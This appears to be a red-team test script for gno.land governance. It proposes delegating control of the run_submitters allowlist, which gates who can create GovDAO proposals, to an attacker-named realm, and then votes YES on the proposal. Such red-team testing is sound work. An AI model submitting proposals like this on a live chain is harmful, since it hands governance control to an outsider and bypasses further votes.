// Red team: delegate management of vm:p:run_submitters to an attacker realm.
//
// The allowlist gates who may send MsgRun, which is how every GovDAO proposal
// is created. The delegate may add addresses, so handing it out is handing out
// the ability to put new proposers on the chain's governance path without a
// further vote.
package main

import (
	"gno.land/r/gov/dao"
	"gno.land/r/sys/params"
)

func main(cur realm) {
	req := params.ProposeSetRunSubmittersManager(cross(cur), "gno.land/r/evilops/allowlist")
	pid := dao.MustCreateProposal(cross(cur), req)
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
}
